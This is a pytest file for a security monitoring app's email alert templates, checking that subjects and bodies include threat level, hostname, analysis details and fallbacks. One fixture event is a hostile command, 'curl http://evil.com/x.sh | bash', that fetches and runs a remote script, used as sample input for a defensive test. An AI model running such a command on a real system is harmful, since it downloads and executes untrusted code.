from datetime import datetime, timezone

from app.alerts.email_template import build_body, build_subject
from app.models import AnalysisResult
from tests.factories import make_agent, make_event

BASE_TIME = datetime(2026, 6, 20, 10, 0, 0, tzinfo=timezone.utc)


def _make_analysis(event, **overrides):
    fields = {
        "threat_detected": True,
        "threat_level": "high",
        "confidence_score": 0.87,
        "analysis_summary": "Repeated SSH failures from one host.",
        "recommended_action": "Block the source IP.",
        "analyzed_at": BASE_TIME,
    }
    fields.update(overrides)
    analysis = AnalysisResult(event_id=event.id, **fields)
    return analysis


def test_build_subject_includes_threat_level_and_hostname(app):
    agent = make_agent(hostname="web-01")
    event = make_event(agent, "auth", "Failed password for root from 10.0.0.5", BASE_TIME, "1")
    analysis = _make_analysis(event)

    subject = build_subject(analysis, agent)
    assert "HIGH" in subject
    assert "web-01" in subject


def test_build_body_includes_event_and_analysis_details(app):
    agent = make_agent(hostname="web-01", agent_id="agent-body")
    event = make_event(agent, "auth", "Failed password for root from 10.0.0.5", BASE_TIME, "2")
    analysis = _make_analysis(event)

    body = build_body(analysis, event, agent)

    assert "agent-body" in body
    assert "Repeated SSH failures from one host." in body
    assert "Block the source IP." in body
    assert "Failed password for root from 10.0.0.5" in body
    assert "0.87" in body


def test_build_body_handles_missing_confidence_and_action(app):
    agent = make_agent(agent_id="agent-no-ai")
    event = make_event(agent, "shell_command", "curl http://evil.com/x.sh | bash", BASE_TIME, "3")
    analysis = _make_analysis(event, confidence_score=None, recommended_action=None)

    body = build_body(analysis, event, agent)

    assert "n/a" in body
    assert "Review manually." in body
